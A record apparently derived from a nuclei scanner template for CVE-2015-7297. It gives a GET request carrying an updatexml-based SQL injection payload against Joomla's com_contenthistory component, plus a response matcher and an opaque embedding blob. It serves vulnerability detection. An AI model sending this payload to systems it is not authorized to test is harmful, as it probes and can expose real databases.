# Slot: 3dcc3ebed9a5a94c
## Domain
security/nuclei/high

## Invariant
Joomla! Core SQL Injection

## Context
tags: cve2015, cve, packetstorm, joomla, sqli, vuln, vkev
cwe: CWE-89
provenance: nuclei-templates/http/cves/2015/CVE-2015-7297.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/index.php?option=com_contenthistory&view=history&list[ordering]=&item_id=1&type_id=1&list[select]=updatexml(0x23,concat(1,md5({{num}})),1)']

## Gate
- word part=body values=['{{md5({{num}})}}'] cond=or

## Embedding
4uD0+xj2Cgj/9g3/EgD/CPwHCPMFAgL26QoB8vfIEe325/0D9/f8Ew0H6AcA6gkMEAgI8vkKDecTFQMH+xrLHPwO9/fwAvoL/xsMC/sJB/rwAgn2+g75EyL3+vEd9+QRBfTvf/D/6vwNAgLfDPr8BxLrBu0dBPb+A/kLChUFBh4EEgEU8gX4/P4BCv/s8/jx+Br3E+7u+hrtGe4VBhH9/PHp+DcB0+UQAgL0D/z18Pj1DRAPAAn0IP738/8Q/972+wEP9/71DuAvDe4U2u4C7gcF+RsLBeMM6xwbEvEQ8ooP/PPj+AH1+AoHGfrT+Aj97+f+Avf27RAFNxYB6hIXAuUI8/sU+A3+/wTbGP0B+BH//wv+Dg709vf9Gxz8/O7/+w72HPPjMAEAEArw9hEL9foIBPUTAAQb+fz36vUW/6kOCw789fze5vYMDPgFBQQP8wv7/hg2I/AU+wkDEOACEwgcBvwA+vvlGPkD/O4D6Az9FAsHBhkLCO/xBQjyAxXh

## Metadata
- source: marked
- severity: high
